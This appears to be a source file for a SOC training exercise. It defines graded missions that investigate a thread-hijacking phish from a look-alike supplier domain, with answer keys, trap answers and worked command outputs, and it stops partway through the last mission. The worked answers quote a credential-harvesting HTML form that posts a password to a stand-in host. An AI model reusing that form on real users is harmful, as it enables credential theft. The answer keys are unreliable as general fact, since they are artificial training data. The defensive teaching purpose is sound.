/**
 * Room "remittance-thread": a reply in a real supplier thread from a look-alike domain, worked on the
 * analysis workstation (src/lib/machine) over image "remittance-thread"
 * (src/lib/missions/machines/remittanceThread.ts): the raw .eml as Exchange Online stored it, the
 * user's mailbox converted with readpst -e, and a UrlClickEvents export.
 *
 *   m1  the road in: the hop that matters, the sender, where replies go, the checks   (fields, fields)
 *   m2  inside the message: the parts, the attachment, its hash, its form              (fields, fields)
 *   m3  the thread behind it: what it answers, the logo, the reply she sent            (fields, fields, fields)
 *   m4  the click: the real URL, the pivot id, who clicked and what happened           (fields, fields)
 *   m5  purge, payment hold, then the finding with its ATT&CK line                     (fields, report)
 *
 * Every answer below was read off the image with the workstation's own tools;
 * remittanceThread.case.test.ts runs those commands and checks they still agree.
 */
import type { MissionTask } from "../types";

const MENTOR = "Katarzyna Wojcik, SOC Lead, GlobalLogis Distribution";
const MACHINE = "remittance-thread";
const EML = "message/NF-2026-4471_reported.eml";
const CSV = "clicks/UrlClickEvents_20261118.csv";

/** Values read off the image. */
export const RT = {
  edgeIp: "203.0.113.77",
  senderClaim: "203.0.113.140",
  eopInternal: "10.167.242.195",
  lookalike: "nordfracht-speditlon.example",
  real: "nordfracht-spedition.example",
  replyTo: "nf.debitoren@postbox-mail.example",
  attSha256: "10736cf3b43049371a78283bfb58e6001e35832088df58e3c6270d2d78f93a87",
  bodySha256: "82dad80bb4f9e4237d504554a0a3856082663b8ad0092e76c49be71f75c0da0c",
  logoSha256: "e225de881d5e4b17a2bc61a2be40bd00f5b5f4d12040b09dc79ad41e383467ba",
  form: "https://docview-secure.example/nf/r.php",
  portal: "https://portal.nordfracht-speditlon.example/remit/NF-2026-4471?r=gl",
  nmid: "c0ef6bd2-b037-7687-08de-1c15501fc914",
  inReplyTo: "<AS8PR03MB7412F62F17B5C52FE2257307A19E8@AS8PR03MB7412.eurprd03.prod.outlook.com>",
  realIp: "198.51.100.40",
};

// ─── M1. The road in ─────────────────────────────────────────────────────────

const AUTH = [
  "SPF, DKIM and DMARC all pass, for the look-alike domain, and compauth passes",
  "SPF passes, but DKIM and DMARC fail",
  "All three fail, and Exchange Online delivered it anyway",
  "DMARC was not checked, so compauth is none",
];

export const REMITTANCE_THREAD_M1: MissionTask = {
  type: "mission",
  id: "remittance-thread-m1",
  heading: "The Road In",
  mentor: MENTOR,
  machine: MACHINE,
  story: "Katarzyna has the reported message on your bench, raw, as Exchange Online stored it. \"Mehmet clicked a link in this and got a block page. Frauke got the same message. Before anything else: where did it really come from, who does it claim to be, and where does a reply go?\"",
  objective: "Read the Received chain to the hop your own mail service recorded, then the sender, the reply address and the authentication results.",
  steps: [
    {
      kind: "fields", id: "hop", xp: 30,
      prompt: "Which **IP address** handed this message to Exchange Online, and at what **time (UTC)** did Exchange Online receive it?",
      fields: [
        {
          id: "ip", label: "IP that handed it to Exchange Online", format: "ip", accept: [RT.edgeIp],
          coach: "Read the Received lines from the bottom up and stop at the first one written by Microsoft's own edge: \"Received: from <helo> (<IP>) by ...mail.protection.outlook.com\". The IP in parentheses after the HELO name is the one Microsoft saw connect.",
          traps: [
            { value: RT.senderClaim, say: "203.0.113.140 is in the line the sender's own Postfix wrote. Anything below Microsoft's first line is written by the sending side and can say anything." },
            { value: "10.8.0.6", say: "10.8.0.6 is the HELO the sender's client gave its own server: a private address, written by the sending side." },
            { value: RT.eopInternal, say: "That is the internal address of Microsoft's edge server itself, in the 'by' part of the line. The connecting IP is in the 'from' part." },
            { value: RT.realIp, say: "198.51.100.40 is where the real Nordfracht's mail comes from. Not this message." },
          ],
        },
        {
          id: "time", label: "Received by Exchange Online (UTC)", format: "utc", placeholder: "yyyy-mm-dd hh:mm", accept: ["2026-11-18 08:47"], tolerance: 0,
          coach: "Microsoft writes its Received lines in UTC (+0000). The sender's Date: and its Postfix line are in the sender's local time.",
          traps: [
            { value: "09:47", say: "09:47 +0100 is the sender's local time, in its Date: header and its Postfix line. Exchange Online's line says 08:47 +0000." },
            { value: "2026-11-18 09:47", say: "09:47 +0100 is the sender's local time, in its Date: header and its Postfix line. Exchange Online's line says 08:47 +0000." },
          ],
        },
      ],
      hint: "Received lines are added on top as a message travels: the bottom one is the oldest. Only the lines your own mail service wrote are trustworthy.",
      where: `\`grep -n -A4 '^Received:' ${EML}\` shows every hop with its folded continuation lines. Or \`emldump.py -I -s Received -E '%RAW%' ${EML}\` (one value per Received header).`,
      try: ["cat README.txt", `emldump.py -I ${EML} | head -20`, `grep -n -A4 '^Received:' ${EML}`],
      worked: "```\n$ grep -n -A4 '^Received:' " + EML + "\n...\n22:Received: from mail.nordfracht-speditlon.example (203.0.113.77) by\n23- DB1PEPF0000C0EF.mail.protection.outlook.com (10.167.242.195) with Microsoft\n24- SMTP Server (version=TLS1_3, cipher=TLS_AES_256_GCM_SHA384) id 15.20.9320.14\n25- via Frontend Transport; Wed, 18 Nov 2026 08:47:13 +0000\n26:Received: from [10.8.0.6] (unknown [203.0.113.140])\n27-\tby mail.nordfracht-speditlon.example (Postfix) with ESMTPSA id 4dCq7N2kVxz1yQ;\n28-\tWed, 18 Nov 2026 09:47:10 +0100 (CET)\n```\nThe lowest line Microsoft wrote is the edge server **DB1PEPF0000C0EF.mail.protection.outlook.com** receiving from **203.0.113.77** at **08:47:13 UTC**. Below it, the sender's own Postfix says an authenticated client (ESMTPSA) at 203.0.113.140 handed it the message: that is the sender's claim, not yours.",
      debrief: "The trusted hop is the first one your own service wrote, and the IP in it is the one you block and look up. The sender's own lines are still useful (here: an authenticated submission from a client behind a VPN-style private address), but you treat them as testimony, never as proof.",
    },
    {
      kind: "fields", id: "who", xp: 35,
      prompt: "Which **domain** is in the From address, where does a **reply** go, and what did Exchange Online's **authentication checks** conclude?",
      fields: [
        {
          id: "domain", label: "Domain of the From address", format: "domain", accept: [RT.lookalike],
          coach: "Copy the domain from the From: header character by character and compare it with the supplier's domain in the earlier, real messages.",
          traps: [
            { value: RT.real, say: "Read it letter by letter: speditLon, with an l where the real domain has an i. The real supplier's domain is nordfracht-spedition.example." },
            { value: "postbox-mail.example", say: "That domain is in Reply-To, not From." },
          ],
        },
        {
          id: "reply", label: "Address a reply goes to", format: "email", accept: [RT.replyTo],
          coach: "A mail client sends a reply to Reply-To when the message has one, and to From only when it does not.",
          traps: [
            { value: "s.kroll@nordfracht-speditlon.example", say: "That is the From address (and the Return-Path, where bounces go). The message carries a Reply-To, and Outlook answers that." },
            { value: "s.kroll@nordfracht-spedition.example", say: "That is the real supplier contact. Nothing in this message sends a reply there." },
          ],
        },
        {
          id: "auth", label: "What the checks concluded", format: "choice", options: AUTH, accept: [AUTH[0]],
          coach: "Read Authentication-Results: spf=, dkim=, dmarc= and compauth=, and the domain each one is about.",
          traps: [
            { value: AUTH[2], say: "Look again: spf=pass, dkim=pass, dmarc=pass and compauth=pass reason=100. The attacker owns this domain, so every check passes for it." },
          ],
        },
      ],
      hint: "From, Reply-To and Return-Path are three different addresses with three different jobs. Authentication-Results tells you which domain each check was about.",
      where: `\`grep -E '^(From|Reply-To|Return-Path|To|Cc):' ${EML}\` and \`grep -A3 '^Authentication-Results:' ${EML}\`.`,
      try: [`grep -E '^(From|Reply-To|Return-Path|To|Cc):' ${EML}`, `grep -A3 '^Authentication-Results:' ${EML}`],
      worked: "```\n$ grep -E '^(From|Reply-To|Return-Path):' " + EML + "\nFrom: Svenja Kroll <s.kroll@nordfracht-speditlon.example>\nReply-To: Svenja Kroll <nf.debitoren@postbox-mail.example>\nReturn-Path: s.kroll@nordfracht-speditlon.example\n$ grep -A3 '^Authentication-Results:' " + EML + "\nAuthentication-Results: spf=pass (sender IP is 203.0.113.77)\n smtp.mailfrom=nordfracht-speditlon.example; dkim=pass (signature was\n verified) header.d=nordfracht-speditlon.example;dmarc=pass action=none\n header.from=nordfracht-speditlon.example;compauth=pass reason=100\n```\nThe From domain is **nordfracht-speditlon.example**: an l where the supplier has an i. A reply goes to **nf.debitoren@postbox-mail.example**. Every check **passes**, all for the look-alike domain, which the attacker registered and set up properly.",
      debrief: "Passing SPF, DKIM and DMARC proves who controls the sending domain, not that the domain is the one your user trusts. A look-alike with its own records passes everything, which is why the domain itself, the Reply-To and the request decide the verdict. Reason 100 means SPF or DKIM passed and aligned with the From domain: nothing for the filter to object to.",
    },
  ],
};

// ─── M2. Inside the message ──────────────────────────────────────────────────

const ASKS = ["Her Microsoft 365 password", "Her bank details", "A one-time code from her phone", "Nothing: it only shows the remittance figures"];

export const REMITTANCE_THREAD_M2: MissionTask = {
  type: "mission",
  id: "remittance-thread-m2",
  heading: "Inside the Message",
  mentor: MENTOR,
  machine: MACHINE,
  story: "\"Nobody opens this in a mail client,\" Katarzyna says. \"We take it apart. The body is quoted-printable, the attachment is base64, and the text calls the attachment a remittance advice: check what it really is. List the parts, dump the attachment decoded, hash it for the block list, and read what it does.\"",
  objective: "List the message's MIME parts with emldump, identify the attachment, hash it decoded, and read the form inside it.",
  steps: [
    {
      kind: "fields", id: "parts", xp: 35,
      prompt: "Which **part number** is the attachment, what is its **file name**, and what is the **SHA-256** of the file as it would be saved?",
      fields: [
        {
          id: "index", label: "Part number (emldump)", format: "int", accept: ["7"],
          coach: "emldump numbers the message itself as 1 and every part after it, depth first. Look for the part with a file name that is not the logo.",
          traps: [
            { value: "5", say: "Part 5 is the HTML body of the message, the one a mail client shows. `-s text/html` selects it because emldump takes the FIRST part of that type. The attachment is also text/html, two parts later." },
            { value: "6", say: "Part 6 is image001.png, the signature logo the HTML body shows inline." },
          ],
        },
        {
          id: "name", label: "Attachment file name", format: "text", accept: ["Remittance_NF-2026-4471.htm"],
          coach: "The name is in brackets at the end of the part's line.",
        },
        {
          id: "sha", label: "SHA-256 of the decoded attachment", format: "hash", accept: [RT.attSha256],
          coach: "Hash the decoded bytes, not the base64 text in the .eml: `-E '%SHA256%'` adds it to every line, or dump the part with -d into sha256sum.",
          traps: [
            { value: RT.bodySha256, say: "That is the hash of part 5, the message body: `-s text/html` took the first text/html part. Select the attachment by its number." },
            { value: RT.logoSha256, say: "That is the logo's hash (part 6)." },
          ],
        },
      ],
      hint: "emldump.py with no option lists the parts: index, M for a container, decoded length, content type, (file name). The warning line above the list is about the file's line endings, not about the message. -E '%SHA256%' adds a hash to each line.",
      where: `\`emldump.py ${EML}\`, then \`emldump.py -E '%SHA256%' ${EML}\` or \`emldump.py -s <part> -d ${EML} | sha256sum\`.`,
      try: [`emldump.py ${EML}`, `emldump.py -E '%SHA256%' ${EML}`],
      worked: "```\n$ emldump.py " + EML + "\nWarning: the first block contains lines that are not a field.\n1: M         multipart/mixed\n2: M         multipart/related\n3: M         multipart/alternative\n4:      1282 text/plain\n5:      1849 text/html\n6:      4797 image/png (image001.png)\n7:      1335 text/html (Remittance_NF-2026-4471.htm)\n$ emldump.py -s 7 -d " + EML + " | sha256sum\n" + RT.attSha256 + "  -\n```\nPart **7** is **Remittance_NF-2026-4471.htm**: the body promised a remittance advice, the file is an HTML page. Its decoded SHA-256 is **" + RT.attSha256 + "**. (The warning on top is emldump 0.0.16 reading a file with Unix line endings: harmless.)",
      debrief: "Exchange's layout is always the same: mixed holds related (the alternative bodies plus inline images) and then the attachments. Hash what the user would save, the decoded bytes: a hash of the base64 text matches nothing anywhere. And never select by type on a phishing message: the first text/html is the body, which is exactly where you do not want to look for the attachment.",
    },
    {
      kind: "fields", id: "form", xp: 35,
      prompt: "Read the attachment without rendering it. Where does its form **send** what is typed, which **mailbox** is it prepared for, and what does it **ask for**?",
      fields: [
        {
          id: "action", label: "Where the form posts (full URL)", format: "url", accept: [RT.form],
          coach: "A form sends its fields to the URL in its action attribute.",
          traps: [
            { value: RT.portal, say: "That is the link in the message body. The attachment's form posts somewhere else: a second host to block." },
          ],
        },
        {
          id: "mailbox", label: "Mailbox it is prepared for", format: "email", accept: ["f.albers@globallogis.example"],
          coach: "One hidden input carries a Base64 value. Decode it.",
          traps: [
            { value: "m.yilmaz@globallogis.example", say: "Mehmet received the same attachment, but the hidden value decodes to Frauke's address: the page was built for the person the thread was addressed to." },
          ],
        },
        { id: "asks", label: "What it asks for", format: "choice", options: ASKS, accept: [ASKS[0]], coach: "Read the visible inputs and the text above them." },
      ],
      hint: "Dump the attachment's part decoded and read the <form>: its action, its hidden inputs, its visible fields.",
      where: `\`emldump.py -s <the attachment's part> -d ${EML} | grep -n -i '<form\\|<input'\`, then decode the hidden value with \`base64 -d\` or \`decode from-base64\`.`,
      try: [`emldump.py ${EML}`],
      worked: "```\n$ emldump.py -s 7 -d " + EML + " | grep -n -i '<form\\|<input'\n20:<form method=\"post\" action=\"https://docview-secure.example/nf/r.php\">\n21:<input type=\"hidden\" name=\"u\" value=\"Zi5hbGJlcnNAZ2xvYmFsbG9naXMuZXhhbXBsZQ==\">\n22:<input type=\"hidden\" name=\"ref\" value=\"NF-2026-4471\">\n24:<input type=\"password\" id=\"pw\" name=\"passwd\" autocomplete=\"off\">\n$ echo Zi5hbGJlcnNAZ2xvYmFsbG9naXMuZXhhbXBsZQ== | base64 -d\nf.albers@globallogis.example\n```\nThe form posts to **https://docview-secure.example/nf/r.php**, carries **f.albers@globallogis.example** in a hidden field and asks for **her password** to \"view the document\". No script at all: a plain form, which is why many filters pass it.",
      debrief: "An HTML attachment that asks for a password is a phishing page shipped inside the message, so it works even when the link in the body is blocked later. It posts to a different host than the link: block both, and search the tenant for the attachment's hash, not only its name.",
    },
  ],
};

// ─── M3. The thread behind it ────────────────────────────────────────────────

const AUTHOR = ["Frauke Albers herself, from GlobalLogis", "Svenja Kroll at the real Nordfracht", "The attacker, in an earlier message", "Mehmet Yilmaz"];
const LOGO = ["Byte-identical to the logo in Nordfracht's real invoice (the same SHA-256)", "A different image under the same file name", "A different image and a different name", "The real invoice has no logo to compare"];
const MEANS = [
  "The sender had a copy of the real thread: someone who can read a mailbox in it, most likely on the supplier's side",
  "Exchange Online added the thread headers itself when it matched the subject line",
  "Safe Links copied the earlier messages into the reply",
  "The look-alike domain is a second domain the real supplier owns",
];
const SAID = ["She signed in on the portal with her GlobalLogis account", "She changed Nordfracht's bank account in SAP", "She only opened the attachment", "She forwarded the message to IT Security"];

export const REMITTANCE_THREAD_M3: MissionTask = {
  type: "mission",
  id: "remittance-thread-m3",
  heading: "The Thread Behind It",
  mentor: MENTOR,
  machine: MACHINE,
  story: "\"This one is not a cold phish,\" Katarzyna says. \"It answers a real conversation, by name, about a real invoice. The admin exported Frauke's mailbox; it is on your bench as one .eml per item. I want to know which message it answers, how the sender could know it, and whether Frauke answered back.\"",
  objective: "Follow In-Reply-To and References into the mailbox export, compare the phish with the real supplier's mail, and find what Frauke sent.",
  steps: [
    {
      kind: "fields", id: "thread", xp: 40,
      prompt: "The phish says it replies to one message. When (**UTC**) was that message sent, **who wrote it**, and from which **IP** does the real Nordfracht's mail reach Exchange Online?",
      fields: [
        {
          id: "when", label: "Sent (UTC)", format: "utc", placeholder: "yyyy-mm-dd hh:mm", accept: ["2026-11-13 10:02"], tolerance: 0,
          coach: "In-Reply-To names exactly one Message-ID. Search the whole export for it: one file has it as its own Message-Id.",
          traps: [
            { value: "2026-11-10 09:14", say: "That is the first Message-ID in References: the start of the thread, the real invoice. In-Reply-To names the message the reply answers directly." },
            { value: "2026-11-13 13:20", say: "That is the real supplier's thank-you, which also references the same message. It is not what the phish answers." },
            { value: "2026-11-13 11:02", say: "11:02 is the local time in the quote line. readpst writes a sent item's Date in UTC (+0000)." },
          ],
        },
        {
          id: "author", label: "Who wrote that message", format: "choice", options: AUTHOR, accept: [AUTHOR[0]],
          coach: "Look at which folder the file with that Message-Id is in.",
          traps: [{ value: AUTHOR[1], say: "The file is in Sent Items: Frauke wrote it. It went to the supplier, which is how it left GlobalLogis." }],
        },
        {
          id: "realip", label: "IP of the real Nordfracht's mail", format: "ip", accept: [RT.realIp],
          coach: "Open a real Nordfracht message in the Inbox (the invoice, or their thank-you) and read the hop Exchange Online recorded, exactly as you did for the phish.",
          traps: [{ value: RT.edgeIp, say: "203.0.113.77 is the look-alike's server. The real supplier's messages arrive from another address." }],
        },
      ],
      hint: "Threads are held together by Message-ID, In-Reply-To and References. grep -r over the export finds every file that mentions an ID.",
      where: `\`grep -A1 '^In-Reply-To\\|^References' ${EML}\`, then \`grep -rl '<that id>' mailbox\` and read the file whose own Message-Id it is.`,
      try: [`grep -A1 '^In-Reply-To\\|^References' ${EML}`, "grep -l 'nordfracht-spedition.example' mailbox/Inbox/*.eml"],
      worked: "```\n$ grep -rl 'AS8PR03MB7412F62F17B5C52FE2257307A19E8' mailbox\nmailbox/Inbox/11.eml\nmailbox/Inbox/8.eml\nmailbox/Sent Items/3.eml\n$ grep -E '^(Date|Message-Id):' 'mailbox/Sent Items/3.eml'\nDate: Fri, 13 Nov 2026 10:02:44 +0000\nMessage-Id: " + RT.inReplyTo + "\n```\nThe phish (Inbox/11) answers **Frauke's own reply of 13 Nov, 10:02 UTC** (Sent Items/3). Inbox/8 is the real supplier's thank-you to that same message. The real Nordfracht mail (Inbox/5, Inbox/8) reaches Exchange Online from **198.51.100.40**, mx-out1.nordfracht-spedition.example.",
      debrief: "Frauke's 13 Nov message went to one outside party: the supplier. A stranger who answers it by Message-ID and quotes it word for word has read it somewhere, and the likeliest place is the supplier's mailbox. That turns the case into two: ours, and a warning Nordfracht needs by phone today.",
    },
    {
      kind: "fields", id: "copy", xp: 30,
      prompt: "Compare the **signature logo** in the phish with the one in Nordfracht's real invoice, and say what the thread headers, the quote and the logo **together** show.",
      fields: [
        {
          id: "logo", label: "The logo in the phish", format: "choice", options: LOGO, accept: [LOGO[0]],
          coach: "Hash every part of both messages with emldump -E '%SHA256%' and compare the image/png lines.",
          traps: [{ value: LOGO[1], say: "Compare the hashes, not the names: both image001.png parts have the same SHA-256." }],
        },
        {
          id: "means", label: "What it shows", format: "choice", options: MEANS, accept: [MEANS[0]],
          coach: "Which of these would put a real Message-ID, a word-for-word quote and the supplier's exact logo bytes into a message from another domain?",
          traps: [
            { value: MEANS[1], say: "Exchange Online does not write In-Reply-To or References into an inbound message. The sender's client wrote them, from a message it had." },
            { value: MEANS[3], say: "Nothing ties the look-alike to Nordfracht: different IP, different DKIM domain, a free-mail-style Reply-To. A supplier does not register its own typo to change bank details." },
          ],
        },
      ],
      hint: "emldump -E '%SHA256%' works on the readpst copies too: their part numbers differ from the raw message, but a hash is a hash.",
      where: `\`emldump.py -E '%SHA256%' ${EML} | grep image\` and \`emldump.py -E '%SHA256%' mailbox/Inbox/5.eml | grep image\`.`,
      try: [`emldump.py -E '%SHA256%' ${EML} | grep image`, "emldump.py -E '%SHA256%' mailbox/Inbox/5.eml"],
      worked: "```\n$ emldump.py -E '%SHA256%' " + EML + " | grep image\n6:      4797 image/png (image001.png) " + RT.logoSha256 + "\n$ emldump.py -E '%SHA256%' mailbox/Inbox/5.eml | grep image\n5:      4797 image/png (image001.png) " + RT.logoSha256 + "\n```\nThe logo is **byte-identical** to the one in the real invoice. With the real Message-ID in In-Reply-To and Frauke's words quoted exactly, the sender **had a copy of the real thread**.",
      debrief: "Copied bytes are evidence of access, not of skill: anyone can draw a similar logo, only someone holding a real message has the same file. Note the part numbers differ (6 in the raw message, 5 in readpst's copy) because readpst rebuilds the MIME tree. Compare content by hash, never by position.",
    },
    {
      kind: "fields", id: "reply", xp: 35,
      prompt: "Did Frauke answer the phish? When (**UTC**), to which **address** did the answer actually go, and what does she **say she did**?",
      fields: [
        {
          id: "when", label: "Her answer, sent (UTC)", format: "utc", placeholder: "yyyy-mm-dd hh:mm", accept: ["2026-11-18 09:06"], tolerance: 0,
          coach: "Sent Items holds what she sent. readpst writes the Date of a sent item in UTC.",
          traps: [{ value: "2026-11-18 09:35", say: "09:35 is her note to Jana Hartmann about the payment run. Her answer to the supplier thread came earlier." }],
        },
        {
          id: "to", label: "Address it went to", format: "email", accept: [RT.replyTo],
          coach: "readpst prints the To display name only. The address is where Outlook sends a reply to that message: its Reply-To.",
          traps: [
            { value: "s.kroll@nordfracht-speditlon.example", say: "Outlook answers the Reply-To when a message has one. The From address only receives the reply when there is no Reply-To." },
            { value: "s.kroll@nordfracht-spedition.example", say: "The real supplier never received this answer: it went to the address the phish put in Reply-To." },
          ],
        },
        {
          id: "said", label: "What she says she did", format: "choice", options: SAID, accept: [SAID[0]],
          coach: "Read the first paragraph of her answer.",
          traps: [{ value: SAID[1], say: "Her 09:35 note to finance says she left the old account in the run until a letter arrives. No bank change was made." }],
        },
      ],
      hint: "grep the Sent Items for the thread's subject, then read the Date, the To and the text.",
      where: "`grep -l 'NF-2026-4471' mailbox/Sent\\ Items/*.eml`, then `sed -n 1,20p 'mailbox/Sent Items/5.eml'`.",
      try: ["grep -H '^Date:\\|^To:' mailbox/Sent\\ Items/*.eml", "grep -l 'NF-2026-4471' mailbox/Sent\\ Items/*.eml"],
      worked: "```\n$ sed -n 1,16p 'mailbox/Sent Items/5.eml'\nStatus: RO\nFrom: Frauke Albers <f.albers@globallogis.example>\nSubject: RE: Invoice NF-2026-4471 / shipment HAM-OSL-44871\nTo: Svenja Kroll\nDate: Wed, 18 Nov 2026 09:06:12 +0000\n...\nI opened the supplier portal from your mail and signed in with my GlobalLogis account as asked, but the page only shows an error after the sign-in.\n```\nShe answered at **09:06 UTC**. The To shows only a display name, so the address is the phish's Reply-To: **nf.debitoren@postbox-mail.example**. She **signed in on the portal**: her password must be treated as known to the attacker. Her 09:35 note to finance says the bank change is on hold.",
      debrief: "A user's own words in Sent Items are evidence: here they turn 'clicked a link' into 'entered credentials', which changes the response from a block to a password reset and a session revoke. Note how readpst hides the address behind a display name: when a field matters, find a second artifact that proves it.",
    },
  ],
};

// ─── M4. The click ───────────────────────────────────────────────────────────

const OUTCOME = ["ClickAllowed", "ClickBlocked", "ClickBlockedByTenantPolicy", "UrlScanInProgress"];

export const REMITTANCE_THREAD_M4: MissionTask = {
  type: "mission",
  id: "remittance-thread-m4",
  heading: "The Click",
  mentor: MENTOR,
  machine: MACHINE,
  story: "\"The link in Frauke's copy is not the link the attacker wrote,\" Katarzyna says. \"Safe Links wrapped it at delivery. Unwrap it, then take the message's Network Message ID to the click export. I want every click on that link, with the minute and what Safe Links decided.\"",
  objective: "Recover the original URL from the Safe Links wrapper, pivot on the Network Message ID, and read every click on it.",
  steps: [
    {
      kind: "fields", id: "link", xp: 35,
      prompt: "What is the **original URL** behind \"supplier portal\", and what is the message's **Network Message ID**?",
      fields: [
        {
          id: "url", label: "Original URL", format: "url", accept: [RT.portal, "https://portal.nordfracht-speditlon.example/remit/NF-2026-4471"],
          coach: "The Safe Links URL carries the original in its url= parameter, percent-encoded. Dump the HTML body decoded first: in the raw file, quoted-printable has broken it across lines and turned = into =3D.",
          traps: [
            { value: "https://eur02.safelinks.protection.outlook.com/", say: "That is Microsoft's wrapper. The original is inside its url= parameter." },
            { value: RT.form, say: "That is where the attachment's form posts. The body's link goes to the portal host." },
          ],
        },
        {
          id: "nmid", label: "Network Message ID", format: "text", accept: [RT.nmid, RT.nmid.replace(/-/g, "")],
          coach: "Exchange Online stamps it in X-MS-Exchange-Organization-Network-Message-Id; X-MS-Office365-Filtering-Correlation-Id carries the same value.",
          traps: [{ value: "5b0e7c2a-9d41-4f63-8a1e-2c7d4b9f0e36", say: "That GUID is the sender's Message-ID (Thunderbird writes a UUID). The Network Message ID is Exchange Online's own id for this delivery." }],
        },
      ],
      hint: "Decode before you search: emldump -s text/html -d gives the HTML body (the first text/html part) as it was before quoted-printable. Then cut the url= parameter out and percent-decode it.",
      where: `\`emldump.py -s text/html -d ${EML} | grep -o 'href=\"[^\"]*\"' | grep -o 'url=[^&]*' | cut -d= -f2 | decode url-decode\`, and \`grep -i 'network-message-id' ${EML}\`.`,
      try: [`emldump.py -s text/html -d ${EML} | grep -o 'href="[^"]*"'`, `grep -i 'network-message-id' ${EML}`],
      worked: "```\n$ emldump.py -s text/html -d " + EML + " | grep -o 'href=\"[^\"]*\"' | grep -o 'url=[^&]*' | cut -d= -f2 | decode url-decode\n" + RT.portal + "\n$ grep -i 'network-message-id' " + EML + "\nX-MS-Exchange-Organization-Network-Message-Id: " + RT.nmid + "\nX-MS-Exchange-CrossTenant-Network-Message-Id: " + RT.nmid + "\n```\nThe link goes to **" + RT.portal + "** (the anchor's originalsrc attribute holds it too). The Network Message ID is **" + RT.nmid + "**; the same GUID, without dashes, sits in the Safe Links data= parameter next to Frauke's address and the tenant ID, but that layout is undocumented, so quote the header.",
      debrief: "Two different IDs, two different jobs: Message-ID is the sender's (and the thread's), the Network Message ID is Microsoft's for one delivery to your tenant, and every Defender table (EmailEvents, UrlClickEvents, EmailAttachmentInfo) keys on it. In the raw file, quoted-printable breaks long URLs with = at the line end: always grep the decoded part.",
    },
    {
      kind: "fields", id: "clicks", xp: 40,
      prompt: "In the click export: when (**UTC**) did Frauke **first** click, **how many times** did she click, what did Safe Links **decide** for her, and what happened when **Mehmet** clicked?",
      fields: [
        {
          id: "first", label: "Frauke's first click (UTC)", format: "utc", placeholder: "yyyy-mm-dd hh:mm", accept: ["2026-11-18 08:58"], tolerance: 0,
          coach: "Filter the CSV on the Network Message ID (or the URL) and on her account.",
          traps: [
            { value: "2026-11-18 08:59", say: "08:59:47 is her second click. The first is a minute earlier." },
            { value: "2026-11-18 09:58", say: "The export is UTC (the Z at the end of each time). 09:58 would be Hamburg time." },
          ],
        },
        { id: "count", label: "Her clicks on that link", format: "int", accept: ["2"], coach: "Count her rows with that Network Message ID." },
        {
          id: "action", label: "Safe Links' decision for her", format: "choice", options: OUTCOME, accept: [OUTCOME[0]],
          coach: "The ActionType column.",
          traps: [{ value: OUTCOME[1], say: "ClickBlocked is Mehmet's row, an hour later, after the URL got a Phish verdict. Frauke's two clicks went through." }],
        },
        {
          id: "mehmet", label: "Mehmet's click", format: "choice", options: OUTCOME, accept: [OUTCOME[1]],
          coach: "His row has the same Network Message ID, and a ThreatTypes value.",
        },
      ],
      hint: "The CSV is one click per line. grep on the Network Message ID keeps only clicks that came from this message, whoever received it.",
      where: `\`grep <the Network Message ID> ${CSV} | cut -d, -f1-3,9\``,
      try: [`head -1 ${CSV}`, "cat clicks/query.kql"],
      worked: "```\n$ grep " + RT.nmid + " " + CSV + " | cut -d, -f1-3,9\n2026-11-18T08:58:31.4472340Z,f.albers@globallogis.example,ClickAllowed,\n2026-11-18T08:59:47.1123601Z,f.albers@globallogis.example,ClickAllowed,\n2026-11-18T10:14:05.8060973Z,m.yilmaz@globallogis.example,ClickBlocked,Phish\n```\nFrauke clicked **twice**, first at **08:58 UTC**, both **ClickAllowed** with no threat verdict yet. Mehmet's click at 10:14 was **ClickBlocked**, ThreatTypes Phish: by then the URL had a verdict. Eight minutes after her first click she wrote that she had signed in.",
      debrief: "Safe Links decides at the moment of the click, with what Microsoft knows then. An allowed click on a URL that is now known bad is a finding in itself: hunt UrlClickEvents for ClickAllowed on every URL that later earned a verdict. The Network Message ID scopes the hunt to this message and nothing else.",
    },
  ],
};

// ─── M5. Recall and hold, then the finding ─────────────────────────────────────────────

const STATUS = [
  "Not made: the old account is still in Friday's run, pending a signed letter",
  "Made in SAP this morning, after Frauke signed in on the portal",
  "Rejected, and Nordfracht has been told by phone",
  "Unknown: nothing in the mailbox mentions it",
];
const CALLBACK = [
  "The supplier master record, from before this thread",
  "The signature of the 18 November message",
  "The Questions line in the HTML attachment",
  "A reply to the Reply-To address, asking them to call",
];

export const REMITTANCE_THREAD_M5: MissionTask = {
  type: "mission",
  id: "remittance-thread-m5",
  heading: "Purge, Hold the Payment, Write the Finding",
  mentor: MENTOR,
  machine: MACHINE,
  story: "\"Before we write anything, two things leave this room today,\" Katarzyna says. \"The purge list for the messaging team and the payment hold for finance. Then the finding: finance will read it. Short sentences, every claim from the evidence, the actions in the order we do them, and the ATT&CK line for the review.\"",
  objective: "Give the purge list and the payment hold, then write the finding.",
  steps: [
    {
      kind: "fields", id: "stop", xp: 35,
      prompt: "1. Find every mailbox that received the message (the headers and the click export).\n2. Find in the mailbox export who in finance decides the run, and what was agreed about the bank change.\n3. Fill in what the purge and the payment hold need.",
      fields: [
        {
          id: "purge", label: "Mailboxes to purge the message from", format: "set", item: "email",
          placeholder: "Addresses, separated by commas",
          accept: ["f.albers@globallogis.example", "m.yilmaz@globallogis.example"],
          coach: "Read To and Cc in the raw message, then the recipients with its Network Message ID in the click export.",
          traps: [{ value: RT.replyTo, item: true, say: "That is the attacker's Reply-To. A purge removes the message from your own tenant's mailboxes." }],
        },
        {
          id: "holder", label: "Who in finance must hold the payment", format: "email",
          accept: ["j.hartmann@globallogis.example"],
          coach: "Who announced the payment run, and who answered Frauke about the Nordfracht account?",
          traps: [{ value: "f.albers@globallogis.example", say: "Frauke is the user whose password was taken. The hold goes to the person who runs the payment: the Head of Finance Operations." }],
        },
        {
          id: "status", label: "Where the bank change stands now", format: "choice", options: STATUS, accept: [STATUS[0]],
          coach: "Read Frauke's 09:35 note to finance and the answer she got.",
          traps: [{ value: STATUS[1], say: "Nothing in the mailbox shows a change in SAP. Frauke left the old account in the run and asked for a signed letter; Jana agreed." }],
        },
        {
          id: "callback", label: "Where the number for the call-back comes from", format: "choice", options: CALLBACK, accept: [CALLBACK[0]],
          coach: "Which source could the attacker not have written?",
          traps: [
            { value: CALLBACK[1], say: "The phish copied the real signature, number included. Today it happens to be right; next time it is the attacker's own line. A number from the message proves nothing." },
            { value: CALLBACK[2], say: "The attachment is the attacker's page. Its Questions line is whatever the attacker typed." },
          ],
        },
      ],
      hint: "Recipients from the headers and the clicks; the hold from the finance mail around 09:35 and 09:51; the call-back from a record that existed before the thread was stolen.",
      where: "message/ (To, Cc), clicks/ (the Network Message ID), and the mailbox export: Sent Items around 09:35 and Inbox around 09:51.",
